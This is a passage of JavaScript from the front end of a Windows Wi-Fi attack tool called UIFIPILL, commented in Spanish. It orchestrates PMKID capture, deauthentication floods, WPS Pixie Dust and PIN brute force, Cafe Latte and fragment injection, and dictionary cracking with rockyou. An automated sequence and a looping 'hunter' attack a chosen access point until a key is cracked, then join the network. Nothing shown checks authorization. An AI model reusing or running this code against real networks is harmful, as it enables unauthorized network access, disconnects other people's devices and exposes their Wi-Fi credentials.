// para TODA la secuencia; en ese caso este paso no debe rechazarse por busy ni
// liberar el lock al terminar — el orquestador lo libera al final.
async function invokeAttack(cmd, args, opts = {}) {
  const ownsLock = !!opts.ownsLock;
  if (!ownsLock) {
    if (attackIsBusy()) { log(`⚠️ Ya hay un ataque en curso; deténlo antes de lanzar ${cmd}.`, 'warn'); return false; }
    setAttackRunning(true, cmd + ' en curso…');
  }
  log(`>>> Rust invoke → ${cmd}  args=${JSON.stringify(args)}`, 'info');
  const t0 = performance.now();
  try {
    const result = await window.__invoke(cmd, args);
    const ms   = Math.round(performance.now() - t0);
    const out  = result?.output || '';

    if (result?.error) {
      log(`[ERROR ${cmd}] ${result.error}`, 'error');
      return false;
    }
    // VERBOSE COMPLETO: la salida íntegra va al log (el historial y el pintado
    // ya son agrupados por frame, así que no satura). Sin recortes de 80 líneas.
    if (out) log(`[${cmd}]:\n${out}`, 'output');
    if (result?.stderr) log(`[${cmd}] stderr:\n${result.stderr}`, 'warn');
    // Panel de resultado WPS: solo si el stdout real trae PIN/PSK.
    if (cmd.startsWith('wps_')) renderWpsResult(out + '\n' + (result?.stderr || ''));
    if (result?.success) {
      log(`✅ ${cmd} completado en ${ms} ms`, 'ok');
      return true;
    } else {
      log(`⚠️  ${cmd} finalizó (code=${result?.exit_code ?? '?'}) en ${ms} ms`, 'warn');
      return false;
    }
  } catch (err) {
    log(`[FATAL ${cmd}] ${err}`, 'error');
    return false;
  } finally {
    if (!ownsLock) setAttackRunning(false);
  }
}

// ── Tools detection ─────────────────────────────────────────────────────────
window.checkToolsStatus = async function () {
  const body = $('tools-status-body');
  if (!body) return;
  body.innerHTML = '<p style="font-size:11.5px;color:var(--muted)">Escaneando binarios…</p>';

  try {
    const result = await window.__invoke('detect_tools');
    const tools = result?.tools || [];
    const ready = result?.ready_count || 0;
    const total  = result?.total || tools.length;

    if (tools.length === 0) {
      body.innerHTML = '<p style="font-size:11.5px;color:var(--red)">No se pudo consultar el estado de herramientas.</p>';
      return;
    }

    let html = '';
    for (const t of tools) {
      const dotClass = t.found ? 'ok' : 'miss';
      const name     = t.found ? t.name : `${t.name}`;
      const path     = t.found ? t.full_path : t.install_hint || 'no encontrado';
      const ver      = t.version;
      html += `<div class="tool-row">
        <span class="tool-dot ${dotClass}"></span>
        <span class="tool-name">${esc(t.name)}</span>
        <span class="tool-path" title="${esc(path)}">${esc(path)}</span>
        <span class="tool-ver">${esc(ver)}</span>
      </div>`;
    }

    const summary = `<p style="font-size:11px;color:${ready === total ? 'var(--green)' : 'var(--orange)'};margin-top:4px">
      ${ready}/${total} herramientas listas ${ready === total ? '✅' : '⚠️ algunas faltan'}
    </p>`;

    body.innerHTML = html + summary;
    log(`Detectadas ${ready}/${total} herramientas listas.${ready < total ? ' Instala las faltantes con los hints mostrados.' : ''}`, ready < total ? 'warn' : 'ok');
  } catch (err) {
    body.innerHTML = `<p style="font-size:11.5px;color:var(--red)">Error consultando herramientas: ${esc(err)}</p>`;
    log(`[detect_tools] ERROR: ${err}`, 'error');
  }
};

window.findTool = async function (name) {
  if (!name) return;
  log(`>>> Buscando herramienta: ${name}`, 'info');
  try {
    const result = await window.__invoke('find_tool_cmd', { name });
    log(result.success ? `✅ ${result.output}` : `❌ ${result.output}`, result.success ? 'ok' : 'error');
  } catch (err) {
    log(`[find_tool] FATAL: ${err}`, 'error');
  }
};

// ── Interface status handler ──────────────────────────────────────────────────
window.doIfaceStatus = async function () {
  log('Obteniendo información del adaptador…', 'info');
  try {
    const result = await window.__invoke('wifi_interface_status');
    log(result?.output || JSON.stringify(result), 'info');
  } catch (err) {
    log(`[wifi_interface_status] ERROR: ${err}`, 'error');
  }
};

// ── List processes handler ────────────────────────────────────────────────────
window.doListProcs = async function () {
  log('Listando procesos de ataque…', 'info');
  try {
    const result = await window.__invoke('list_attack_processes');
    const out = result?.output || JSON.stringify(result) || 'No hay procesos activos.';
    log(out, 'info');
  } catch (err) {
    log(`[list_attack_processes] ERROR: ${err}`, 'error');
  }
};

window.doCleanup = async function () {
  const bssid = getSelectedBssid();
  log('Limpiando temporales de captura…', 'info');
  try {
    const result = await window.__invoke('cleanup_temp_files', { bssid: bssid || undefined, keepResults: true });
    if (result) {
      log(`Limpieza completada: ${result.deleted.length} eliminados, ${result.kept.length} conservados.`, 'ok');
      if (result.errors.length) log('Errores: ' + result.errors.join('; '), 'warn');
    }
  } catch (err) {
    log('[cleanup] FATAL: ' + err, 'error');
  }
};

// ── Init ─────────────────────────────────────────────────────────────────────
// La versión que pinta la UI sale SIEMPRE del binario en ejecución (fuente
// única real), no de un literal en el HTML. El HTML ya trae la versión
// inyectada en build (vite.config.ts) como respaldo para el navegador/dev.
window.syncAppVersion = async function () {
  try {
    const v = await getVersion();
    if (!v) return;
    const badge = document.getElementById('app-version');
    if (badge) badge.textContent = 'v' + v;
    const brand = document.getElementById('brand-version');
    if (brand) brand.textContent = 'v' + v;
    const nav = document.getElementById('nav-version');
    if (nav) nav.textContent = 'v' + v + ' · Rust + Tauri';
    document.title = 'UIFIPILL v' + v;
    // Tauri no refleja document.title en la ventana nativa: se fija por API.
    // De paso deja la version visible en la barra de tareas (prueba en vivo).
    try { await getCurrentWindow().setTitle('UIFIPILL v' + v); } catch (e2) {}
  } catch (e) { /* dev en navegador: queda la versión inyectada en el build */ }
};
window.syncAppVersion();

window.showTab('attack');

// Auto-scan con manejo de errores - no bloquea el inicio
setTimeout(async () => {
    try {
        // 2026-12-04: si una captura AIC anterior dejo el dongle en WinUSB, la
        // antena no aparece como WiFi (netsh=0). Restaurar vendor ANTES de
        // escanear. Solo actua si hace falta (idempotente); sin exito simulado:
        // el backend verifica el binding real y devuelve success honesto.
        try {
            const rr = await window.__invoke('aic_vendor_restore');
            if (rr && rr.success) log('[antena] ' + rr.message, 'ok');
            else if (rr && rr.message && !/no encontrado|no encontrados/i.test(rr.message)) log('[antena] ' + rr.message, 'warn');
        } catch (e) { console.error('Restauración vendor AIC falló:', e); }
        // 2026-12-03: arranque automático + reintentos; NO espera a que el
        // usuario pulse «Escanear».
        await window.autoScanOnStartup();
    } catch (e) {
        console.error('Auto-scan falló:', e);
    }
    try {
        await window.loadCrackAssets();
    } catch (e) {
        console.error('Crack assets falló:', e);
    }
    // E0-20 / D-07: avisar al arrancar si hashcat no tiene backend OpenCL.
    try {
        const cb = await window.__invoke('crack_backend_check');
        window._crackBackend = cb;
        if (cb && !cb.ready) log('[crack] ' + cb.message, 'warn');
    } catch (e) { console.error('Preflight crack falló:', e); }
    // UAC: la app se relanza elevada al abrir (release). Este aviso confirma
    // que la sesion ya es admin y que los ataques no volveran a pedir permiso.
    try {
        const el = await window.__invoke('is_elevated');
        window._isElevated = !!el;
        log(el
            ? '[admin] UAC concedido al arrancar: los ataques no volverán a pedir permiso en esta sesión.'
            : '[admin] sin elevación: Windows pedirá UAC al lanzar el primer ataque (o cancela el aviso al abrir).',
            el ? 'ok' : 'warn');
    } catch (e) { console.error('Comprobación de elevación falló:', e); }
    // Reanudar el cazador automático si había un objetivo guardado.
    try { window.maybeAutoHunter(); } catch (e) { console.error('Cazador:', e); }
}, 600);// AUTO-ATTACK MAESTRO
// Ejecuta todos los ataques disponibles en secuencia contra un objetivo

window.autoAttack = async function () {
  // Botón ⚡ Auto de la barra scan-attack: misma secuencia honesta que el
  // Auto-Ataque grande (solo pasos implementados; RF solo si hay TX).
  return window.startAutoAttack();
};


// QUICK ATTACK - ataque rapido directo
window.quickAttack = async function (type) {
  if (attackIsBusy()) { log('⚠️ Ya hay un ataque en curso; deténlo antes de lanzar otro.', 'warn'); return false; }
  const bssid = getSelectedBssid();
  if (!bssid) return;
  // Cualquier ataque rápido con AIC8800D80 sola (sin monitor: Npcap no inyecta
  // ni captura, medido) se resuelve con el flujo integrado de 1 paso:
  // cliente real si lo hay (deauth) y clientless (auth+assoc → M1/PMKID) si no.
  try {
    const rep = await window.__invoke('detect_adapters');
    const roles = window.uifipillPickRoles((rep && rep.adapters) || []);
    if (!roles.monitor && window.uifipillIsAic(roles.any)) {
      const ssid = targetSsid();
      if (!ssid) {
        log('[aic] falta SSID: selecciona la red (o escríbelo) para generar el .22000.', 'warn');
        return false;
      }
      log('[aic] AIC8800D80 sin monitor: ' + type + ' → handshake 1 paso integrado.', 'warn');
      showProgress(true);
      return window.runAicHandshake({ bssid, ssid, channel: selectedChannel() });
    }
  } catch (e) { log('[aic] sonda de adaptadores: ' + e, 'warn'); }
  if (type === 'pmkid') {
    const iface = valOrEmpty($('pmkid-iface').value) || undefined;
    log('Quick attack: PMKID capture en ' + bssid, 'warn');
    showProgress(true);
    return invokeAttack('pmkid_capture', { bssid, channel: selectedChannel(), durationSeconds: 60, iface });
  }
  if (type === 'deauth') {
    const iface = valOrEmpty($('deauth-iface').value) || undefined;
    log('Quick attack: Deauth en ' + bssid, 'warn');
    showProgress(true);
    return invokeAttack('deauth_inject', { bssid, clientMac: undefined, count: 5, iface });
  }
};

// Clear selection
window.clearSelection = function () {
  const sel = document.getElementById('attack-bssid');
  if (sel) sel.value = '';
  const auto = document.getElementById('auto-bssid');
  if (auto) auto.value = '';
  const wtxt = $('wps-target-txt');
  if (wtxt) { wtxt.textContent = '— sin seleccionar —'; wtxt.style.color = 'var(--muted)'; }
  // Sin objetivo: se ocultan las dos barras (la del scan dejaba SSID obsoleto)
  // y el veredicto + recomendaciones del perfil (pertenecían a la red quitada).
  const sab = document.getElementById('scan-attack-bar');
  if (sab) sab.style.display = 'none';
  const tv = document.getElementById('target-verdict');
  if (tv) tv.style.display = 'none';
  window._profile = null;
  clearRecommendations();
  renderTargetBar(); // oculta la barra sticky: ya no hay objetivo
  log('Seleccion limpiada', 'info');
};

// WPS Pixie Dust -> Linux-only: reaver -K 1 en WSL2 (RT73/2,4 GHz).
window.doWpsPixieDust = async function () {
  const bssid = valOrEmpty(document.getElementById('pixie-bssid').value);
  const chEl = document.getElementById('pixie-chan');
  const chRaw = chEl ? valOrEmpty(chEl.value) : '';
  const channel = chRaw ? parseInt(chRaw) : selectedChannel();
  if (!bssid) { log('Especifica el BSSID del AP.', 'warn'); return; }
  if (!claimAttack(`wpspix_${bssid.replace(/:/g,'')}`)) return false;
  showProgress(true);
  updateProgress(10, 'WPS Pixie (Linux/reaver -K 1)...');
  setAttackRunning(true, 'Linux: reaver Pixie en curso…');
  try {
    const r = await window.__invoke('linux_reaver', { bssid, channel, pin: null, pixie: true, seconds: 90 });
    if (r && r.output) log(r.output, 'ok');
    if (r && r.message) log('[linux] ' + r.message, r.success ? 'ok' : 'warn');
    renderWpsResult((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    log('[linux] WPS Pixie FATAL: ' + e, 'error');
    return false;
  } finally {
    currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

// Fragment Injection
window.doFragment = async function () {
  const bssid = valOrEmpty(document.getElementById('frag-bssid').value);
  const iface = valOrEmpty(document.getElementById('frag-iface').value) || undefined;
  if (!bssid) { log('Especifica el BSSID del AP.', 'warn'); return; }
  showProgress(true);
  return invokeAttack('fragment_inject', { bssid, iface });
};

// Cafe Latte
window.doCafeLatte = async function () {
  const bssid = valOrEmpty(document.getElementById('latte-bssid').value);
  const mac   = valOrEmpty(document.getElementById('latte-mac').value);
  const iface = valOrEmpty(document.getElementById('latte-iface').value) || undefined;
  if (!bssid || !mac) { log('Especifica BSSID y MAC del cliente.', 'warn'); return; }
  showProgress(true);
  return invokeAttack('cafe_latte_attack', { bssid, clientMac: mac, iface });
};

// Interactive Inject
window.doInteractive = async function () {
  const iface = valOrEmpty($('inter-iface').value) || undefined;
  showProgress(true);
  return invokeAttack('interactive_inject', { iface });
};

// Auto-attack maestro 8 pasos
window.startAutoAttack = async function () {
  if (attackIsBusy()) { log('⚠️ Ya hay un ataque en curso; deténlo antes de lanzar otro.', 'warn'); return; }
  const bssid = getSelectedBssid();
  if (!bssid) {
    log('Auto-ataque: sin BSSID. Escanea primero o usa Scan + Auto Ataque.', 'warn');
    return;
  }
  const wordlist = valOrEmpty(document.getElementById('auto-wordlist').value) || undefined;
  const iface    = valOrEmpty(document.getElementById('auto-iface').value) || undefined;

  log('==============================', 'warn');
  log(' AUTO-ATTACK INICIADO', 'warn');
  log(' Objetivo: ' + bssid, 'warn');
  log(' Wordlist: ' + (wordlist || 'por defecto'), 'warn');
  log('==============================', 'warn');

  const autoCh9 = selectedChannel();
  const clean9 = bssid.replace(/:/g, '');
  const essid9 = targetSsid();

  // 2026-12-03: con AIC8800D80 sola no hay modo monitor (0 tramas, medido
  // 2026-11-27). El Auto-Ataque de WSL/Npcap no puede capturar: se delega al
  // flujo de 1 paso (simpleAttack → aic_handshake) en vez de fallar en el paso 3.
  try {
    const repA = await window.__invoke('detect_adapters');
    const rolesA = window.uifipillPickRoles((repA && repA.adapters) || []);
    if (!rolesA.monitor && window.uifipillIsAic(rolesA.any)) {
      log('[auto] Única radio = AIC8800D80 (sin monitor): se delega al handshake de 1 paso (Atacar).', 'warn');
      return await window.simpleAttack();
    }
  } catch (e) { log('[auto] sonda de adaptadores: ' + e, 'warn'); }

  // ── Detección WSL HONESTA: 3 niveles, con fallback a ruta nativa ──
  // 1) binario wsl  2) distro WSL2 arranca  3) iface wlan0 presente.
  // Solo `wsl --version` da falsos positivos (WSL instalado, distro no).
  let useWsl = false;
  try {
    const wslCheck = await window.__invoke('wsl_is_available');
    if (wslCheck && wslCheck.success) {
      log('wsl.exe presente: verificando distro WSL2…', 'info');
      const distro = await window.__invoke('wsl_exec', { command: '/bin/true', args: [], timeoutSecs: 20 });
      if (distro && distro.success) {
        log('Distro WSL2 OK: verificando interfaz wlan0…', 'info');
        const ifaceChk = await window.__invoke('wsl_exec', { command: '/usr/sbin/ip', args: ['link', 'show', 'wlan0'], timeoutSecs: 20 });
        if (ifaceChk && ifaceChk.success) {
          useWsl = true;
          log('WSL2 LISTO (distro + wlan0): se usará para ataques que requieren inyección.', 'ok');
        } else {
          log('WSL2 responde pero sin wlan0: el USB no está attach. Fallback a ruta Windows nativa.', 'warn');
          log('(Puedes attach el USB en la tarjeta WSL2 y reintentar.)', 'info');
        }
      } else {
        log('WSL2 no arranca (' + (distro?.stderr || distro?.message || 'sin distro') + '). Fallback a ruta Windows nativa.', 'warn');
      }
    } else {
      log('WSL2 no disponible: se usará solo ruta Windows nativa.', 'warn');
    }
  } catch (e) {
    log('No se pudo verificar WSL2: ' + e + ' — ruta Windows nativa.', 'warn');
  }

  if (useWsl) {
    const busidEl = document.getElementById('wsl-busid');
    const busid = busidEl ? busidEl.value.trim() : '1-5';
    log('Auto-attach USB a WSL2 (busid=' + busid + ')…', 'info');
    try {
      const attach = await window.__invoke('wsl_attach', { busid });
      if (attach && attach.success) {
        log('USB attach a WSL2 OK.', 'ok');
      } else {
        log('USB attach falló: ' + (attach ? attach.message : 'error') + ' — Fallback a ruta Windows nativa.', 'warn');
        useWsl = false;
      }
    } catch (e) {
      log('USB attach error: ' + e + ' — Fallback a ruta Windows nativa.', 'warn');
      useWsl = false;
    }
  }

  const steps = [];
  if (useWsl) {
    steps.push(
      { n: '1/9 - PMKID (WSL2)', cmd: 'wsl_pmkid_capture', args: { iface: 'wlan0', channel: autoCh9 || 11, durationSecs: 60 }, bgId: null },
      { n: '2/9 - Wash (WSL2)', cmd: 'wsl_wash', args: { iface: 'wlan0', channel: autoCh9 || 11, durationSecs: 20 }, bgId: null },
      { n: '3/9 - Deauth (WSL2)', cmd: 'wsl_deauth', args: { iface: 'wlan0', bssid, count: 10, channel: autoCh9 || 11 }, bgId: null },
      { n: '4/9 - Reaver (Linux)', run: async () => (await linuxReaverAutomated({ bssid, channel: autoCh9 || 11, pin: null, pixie: false, seconds: 60 })).success, bgId: null },
      { n: '5/9 - Convertir/crack (Win)', cmd: 'list_crack_assets', args: {}, bgId: null }
    );
  } else {
    // ── Ruta Windows NATIVA: solo lo implementado y funcional (sin TX) ──
    // perfil → monitor → captura Npcap → conversión .22000 → inspección →
    // crack → keygen → (conexión si el crack acierta). Los pasos RF solo se
    // añaden si check_injection_capability confirma TX.
    let natGuid = null, natPcap = null, natHash = null;

    steps.push({ n: '1/7 - Perfil del objetivo', run: async () => {
      try {
        const p = await window.__invoke('profile_target', { bssid });
        log(`[perfil] ${p.ssid}: ${p.title}`, 'info');
        log(p.detail, 'info');
        return true;
      } catch (e) { log(`[perfil] ${e}`, 'warn'); return false; }
    }});

    steps.push({ n: '2/7 - Modo monitor', run: async () => {
      try {
        const rep = await window.__invoke('detect_adapters');
        const ad = window.uifipillPickRoles((rep && rep.adapters) || []).monitor;
        if (!ad) { log('Sin adaptador con modo monitor: la captura necesita uno (modal «Activar modo monitor»).', 'warn'); return false; }
        const r = await window.__invoke('activate_monitor', { ifaceGuid: ad.guid, channel: autoCh9 });
        log(`[monitor] ${ad.chipset}: ${r.message}`, r.success ? 'ok' : 'warn');
        if (r.success || (ad.monitor_active)) natGuid = ad.guid;
        return !!natGuid;
      } catch (e) { log(`[monitor] ${e}`, 'warn'); return false; }
    }});

    steps.push({ n: '3/7 - Captura Npcap nativa (60s)', run: async () => {
      if (!natGuid) { log('Captura omitida: sin GUID NPF. Activa el modo monitor y reintenta.', 'warn'); return false; }
      try {
        const r = await window.__invoke('native_capture', { ifaceGuid: natGuid, durationSecs: 60 });
        log(r.message, r.success ? 'ok' : 'error');
        if (r.success && r.output_file) {
          natPcap = r.output_file;
          const conv = $('convert-native-pcap'); if (conv) conv.value = r.output_file;
          return true;
        }
        return false;
      } catch (e) { log(`[captura] ${e}`, 'error'); return false; }
    }});

    steps.push({ n: '4/7 - Convertir a .22000', run: async () => {
      if (!natPcap) { log('Conversión omitida: no hay captura previa.', 'warn'); return false; }
      try {
        const c = await window.__invoke('pcap_to_22000', { pcapPath: natPcap });
        (c.messages || []).forEach(m => log('[convert] ' + m, 'info'));
        if (c.success && c.hash_count > 0) {
          natHash = c.output_file;
          markMaterialOrigin(c.output_file, bssid, '');
          const cx = $('crack-hash'); if (cx) cx.value = c.output_file;
          const ih = $('insp-hash'); if (ih) ih.value = c.output_file;
          return true;
        } else {
          log('Sin PMKID/EAPOL en la captura: hace falta tráfico de clientes contra el AP en su canal.', 'warn');
          return false;
        }
      } catch (e) { log(`[convert] ${e}`, 'error'); return false; }
    }});

    steps.push({ n: '5/7 - Inspeccionar hash', run: async () => {
      if (!natHash) { log('Inspección omitida: sin .22000.', 'warn'); return false; }
      try {
        const s = await window.__invoke('inspect_hash', { hashPath: natHash });
        log(`[inspect] total=${s.total} PMKID=${s.pmkid} challenge=${s.challenge} authorized=${s.authorized} ESSID=${(s.essids||[]).join(',')||'?'}`, 'info');
        return true;
      } catch (e) { log(`[inspect] ${e}`, 'warn'); return false; }
    }});

    steps.push({ n: '6/7 - Crack (diccionario)', run: async () => {
      if (!natHash) { log('Crack omitido: sin .22000.', 'warn'); return false; }
      try {
        const a = await window.__invoke('list_crack_assets');
        const wl = (a.wordlists || []).find(w => w.toLowerCase().includes('rockyou')) || (a.wordlists || [])[0];
        if (!wl) { log('Sin wordlists detectadas: instala rockyou.txt en tools/.', 'warn'); return false; }
        log('Wordlist: ' + wl, 'info');
        const r = await window.__invoke('pmkid_crack', { hashFile: natHash, wordlist: wl });
        log(r.output || r.stderr, r.success ? 'ok' : 'warn');
        if (r.success) {
          const m = (r.output || '').split('\n').find(l => l.includes('PASSWORD:'));
          const pass = m && m.split('PASSWORD:')[1]?.trim().split(':').pop();
          if (pass && essid9) {
            log('✅ CLAVE ENCONTRADA: ' + pass + ' — conectando…', 'ok');
            const cs = $('conn-ssid'); if (cs) cs.value = essid9;
            const cp = $('conn-pass'); if (cp) cp.value = pass;
            try {
              const c = await window.__invoke('wifi_connect', { ssid: essid9, password: pass });
              log(c.success ? '✅ CONECTADO a ' + essid9 : '⚠️ No conectó: ' + (c.stderr || c.output), c.success ? 'ok' : 'warn');
            } catch (e) { log('[connect] ' + e, 'warn'); }
          }
          return !!r.success;
        }
      } catch (e) { log(`[crack] ${e}`, 'error'); return false; }
    }});

    steps.push({ n: '7/7 - Keygen (claves por defecto)', run: async () => {
      const ssid = essid9;
      if (!ssid) { log('Keygen omitido: SSID desconocido (red oculta o sin scan).', 'warn'); return false; }
      try {
        const det = await window.__invoke('keygen_detect', { ssid });
        if (!det.success) { log('[keygen] ' + (det.output || det.stderr || 'sin algoritmo conocido para este SSID'), 'warn'); return false; }
        const r = /thomson/i.test(det.output || '')
          ? await window.__invoke('thomson_run', { ssid, bssid, maxKeys: 5 })
          : await window.__invoke('keygen_run', { ssid, bssid });
        const pre = $('keygen-out'); if (pre) pre.textContent = r.output || r.stderr;
        log(r.output || r.stderr, r.success ? 'ok' : 'warn');
        if (r.success) log('Candidatos keygen listos: pruébalos con wifi_connect o verifica contra el hash.', 'info');
        return !!r.success;
      } catch (e) { log(`[keygen] ${e}`, 'error'); return false; }
    }});

    // Pasos RF: si la inyección está soportada, añade WPS; si no (RT3070+Npcap),
    // intenta deauth USB crudo + captura Npcap durante la reconexión.
    try {
      const inj = await window.__invoke('check_injection_capability', { ifaceGuid: natGuid || iface || '' });
      if (inj.supported) {
        const npf = natGuid ? `NPF_{${natGuid}}` : iface;
        steps.push(
          { n: 'RF - WPS Pixie Dust (Linux)', run: async () => (await linuxReaverAutomated({ bssid, channel: autoCh9 || 11, pin: null, pixie: true, seconds: 60 })).success, bgId: `wpspix_${clean9}` },
          { n: 'RF - WPS PIN Bruteforce (Linux)', run: async () => (await linuxReaverAutomated({ bssid, channel: autoCh9 || 11, pin: null, pixie: false, seconds: 60 })).success, bgId: `wpsr_${clean9}` }
        );
        log('Inyección disponible: se añaden pasos WPS.', 'ok');
      } else {
        // RT3070+Npcap: inyección no soportada por Npcap (err 31, Npcap #85).
        // Intentar deauth por USB crudo (WinUSB) → cliente se reconecta → capturar handshake.
        // NOTA: mientras el chip está en WinUSB, Npcap NO lo ve. El flujo:
        //   1) usb_raw_init (canal + radio ON, sin kick FIRMWARE(8))
        //   2) usb_raw_deauth (frames deauth al objetivo)
        //   3) Esperar 2-5s para reconexión
        //   4) usb_raw_restore (revertir a managed, Npcap vuelve a ver la antena)
        //   5) Captura Npcap de EAPOL
        // Si el chip RT3070 no está disponible o falla, se omite y sigue captura pasiva.
        const st = await window.__invoke('usb_raw_status');
        if (st.success && st.message && st.message.includes('vivo')) {
          log('Inyección no soportada por Npcap: intentando deauth USB crudo + captura posterior.', 'warn');
          // Init radio en canal del objetivo
          const iniR = await window.__invoke('usb_raw_init', { channel: autoCh9 || 11 });
          if (iniR && iniR.success) log('Chip USB init OK, canal ' + (autoCh9 || 11) + '.', 'ok');
          else { log('Chip USB init FALLÓ (canal ' + (autoCh9 || 11) + '): ' + ((iniR && iniR.message) || 'sin respuesta') + '. Se omite el deauth USB.', 'warn'); }
          // Deauth al objetivo (broadcast por defecto; si hay cliente específico, usar bssid+client)
          const deauthR = await window.__invoke('usb_raw_deauth', { bssid, channel: autoCh9 || 11, count: 10, target_mac: undefined, reason: 7, delay_ms: 100 });
          log('[usbraw] ' + deauthR.message, deauthR.success ? 'ok' : 'warn');
          if (deauthR.success && iniR && iniR.success) {
            // Dar tiempo al cliente para reconectar (2-5s típico)
            log('Esperando reconexión del cliente (3s) para capturar handshake…', 'info');
            await new Promise(r => setTimeout(r, 3000));
            // Restaurar antenna a managed (Npcap la volverá a ver). usb_raw_restore
            // SOLO lanza la elevación: NO afirmamos "restaurada" sin verificar.
            const rr = await window.__invoke('usb_raw_restore', {});
            log('[usbraw] Restauración a managed lanzada (' + ((rr && rr.message) || '') + '); se verificará con la captura Npcap.', 'info');
          } else {
            log('Deauth USB crudo falló; continuando con captura pasiva. Mensaje: ' + deauthR.message, 'warn');
          }
        } else {
          log('Chip USB no disponible o no listo: se omiten pasos RF y se captura pasiva.', 'warn');
        }
        // Después del intento USB, continuar con la captura Npcap normal (paso 3/7 del auto-ataque)
        // que ya está definido más abajo en los steps.push de native_capture
      }
    } catch (e) { log('check_injection_capability/usb_raw: ' + e, 'warn'); }
  }

  window._autoStop = false;
  showProgress(true);
  setAttackRunning(true, 'Auto-ataque en curso…');
  // Cierre honesto: se cuenta qué pasos consiguieron algo real. Si todo se
  // omitió (sin adaptador, sin captura, sin hash…), el banner final lo dice
  // en vez de un «COMPLETADO» falso.
  let autoOk = 0, autoMiss = 0;
  for (const step of steps) {
    if (window._autoStop) { log('Auto-ataque cancelado por el usuario.', 'warn'); break; }
    const btn = document.getElementById('autoAttackBtn');
    if (btn) btn.textContent = step.n;
    updateProgress(10 + Math.round(80 * steps.indexOf(step) / steps.length), step.n);
    log('[' + step.n + ']...', 'warn');
    currentAttackId = step.bgId || null;
    let stepOk = false;
    if (step.run) { try { stepOk = (await step.run()) === true; } catch (e) { log(`[${step.n}] error: ${e}`, 'error'); } }
    else stepOk = (await invokeAttack(step.cmd, step.args, { ownsLock: true })) === true;
    if (stepOk) autoOk++; else autoMiss++;
  }
  currentAttackId = null;
  showProgress(false);
  setAttackRunning(false);
  window._autoStop = false;

  try {
    const cleanup = await window.__invoke('cleanup_temp_files', { bssid, keepResults: true });
    if (cleanup) {
      log(`Limpieza: ${cleanup.deleted.length} archivos eliminados, ${cleanup.kept.length} conservados.`, 'info');
      if (cleanup.errors.length) log('Errores limpieza: ' + cleanup.errors.join('; '), 'warn');
    }
  } catch (e) {
    log('Limpieza pos-ataque falló: ' + e, 'warn');
  }

  log('==============================', autoOk > 0 ? 'ok' : 'warn');
  if (autoOk > 0) {
    log(` AUTO-ATTACK COMPLETADO: ${autoOk} paso(s) con resultado, ${autoMiss} omitido(s)/fallido(s)`, 'ok');
  } else {
    log(` AUTO-ATTACK SIN RESULTADO: ${autoMiss} paso(s) omitidos o fallidos (revisa los avisos de arriba)`, 'warn');
  }
  log('==============================', autoOk > 0 ? 'ok' : 'warn');
  const btn2 = document.getElementById('autoAttackBtn');
  if (btn2) btn2.textContent = 'Auto-Ataque';
};


// Helper: espera a que termine un ataque bg (attack-completed/attack-error) por id.
// 1.0.107: registro de esperas vivas para que Detener las resuelva al
// instante (sin esto, una espera sin completion/evento perdido colgaba la
// orquestación para siempre; el watchdog tampoco limpiaba el flag).
const _attackWaiters = new Set();
window._resolveAttackWaiters = function () {
  const payload = { ok: false, detenido: true };
  for (const f of [..._attackWaiters]) { try { f(payload); } catch (e) {} }
};
function waitForAttack(id, timeoutMs) {
  return new Promise((resolve) => {
    let done = false;
    let un1 = null, un2 = null, timer = null;
    const finish = (payload) => {
      if (done) return; done = true;
      _attackWaiters.delete(finish);
      try { if (un1) un1(); } catch {}
      try { if (un2) un2(); } catch {}
      if (timer) clearTimeout(timer);
      resolve(payload);
    };
    _attackWaiters.add(finish);
    listen('attack-completed', (e) => {
      const p = e.payload || e || {};
      if (p.id === id) finish({ ok: true, p });
    }).then(u => { un1 = u; if (done) try { u(); } catch {} });
    listen('attack-error', (e) => {
      const p = e.payload || e || {};
      if (p.id === id) finish({ ok: false, p });
    }).then(u => { un2 = u; if (done) try { u(); } catch {} });
    if (timeoutMs) timer = setTimeout(() => finish({ ok: false, timeout: true }), timeoutMs);
  });
}

// ── Auto-caza EAPOL (opción del usuario 2026-11-27) ──────────────────────
// Checkbox #auto-hunt-toggle (marcado por defecto). Al lanzar cualquier ataque,
// el cazador queda EN BUCLE siguiendo atacando y buscando EAPOLs hasta capturar.
// Solo se para con «Detener» (o al capturar material real). Respeta M-09: NO se
// reactiva al abrir la app, solo tras un ataque iniciado por el usuario.
window._autoHunt = true;
window.setAutoHunt = function (on) {
  window._autoHunt = !!on;
  const t = $('auto-hunt-toggle'); if (t) t.checked = window._autoHunt;
  log(window._autoHunt
    ? 'Auto-caza EAPOL ACTIVADA: tras atacar, el cazador seguirá en bucle buscando EAPOL.'
    : 'Auto-caza EAPOL desactivada: el cazador no se reanudará tras el ataque.', 'warn');
};
// ── Cazador automático para AIC8800D80 (sin Npcap monitor) ──────────────────
// Con el MODO AUTOMÁTICO activado, en vez de una sola pasada, REPITE la captura
// + deauth/flood + reintento contra el objetivo en bucle hasta conseguir
// material crackeable (M1+M2 / PMKID -> .22000) o hasta «Detener». `aic_lock`
// + `_aicBusy` garantizan una sola captura AIC a la vez (un solo UAC reutilizado).
window._aicHuntActive = false;
window._aicHuntStopRequested = false;
window.startAicHunter = function (bssid, ssid, channel) {
  if (window._aicHuntActive) return false; // ya cazando AIC hacia este objetivo
  // F3 cont.88: no rearmar por reanudación vieja tras Detener.
  if (window._aicHuntStopRequested || window._aicCancelRequested || window._simpleStop || window._hunterStopRequested) return false;
  const freq = window.channelToFreqMhz(channel);
  if (!freq) return false;
  const band = freq >= 4900 ? '5 GHz' : '2.4 GHz';
  window._aicHuntActive = true;
  window._aicHuntStopRequested = false;
  window._aicCancelRequested = false;
  // Si el cazador se reinicia tras un ataque (maybeStartAutoHunt), ya NO esta
  // pausado: limpiar _hunterPaused evita que pauseHunterForAttack haga early
  // return en el siguiente ataque (bug de contencion).
  window._hunterPaused = false;
  window._hunterPausedAic = false;
  window._aicHuntTarget = { bssid, ssid, channel };
  log('[cazador-aic] MODO AUTOMÁTICO AIC8800D80: ' + (ssid || '') + ' ' + bssid + ' CH' + channel +
      ' · ' + band + ' (' + freq + ' MHz). Bucle re-deauth + captura hasta M1+M2/PMKID, «Detener» o 3 intentos seguidos sin efecto.', 'warn');
  (async () => {
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    // Sin tope de intentos por defecto (decisión usuario 2026-12-10): si
    // «automático» está marcado, el cazador NO finaliza hasta pulsar Detener
    // (o lograr material, o 3 intentos seguidos con deauth sin efecto —
    // tope 1.0.105 aprobado por el usuario tras verlo en bucle inútil).
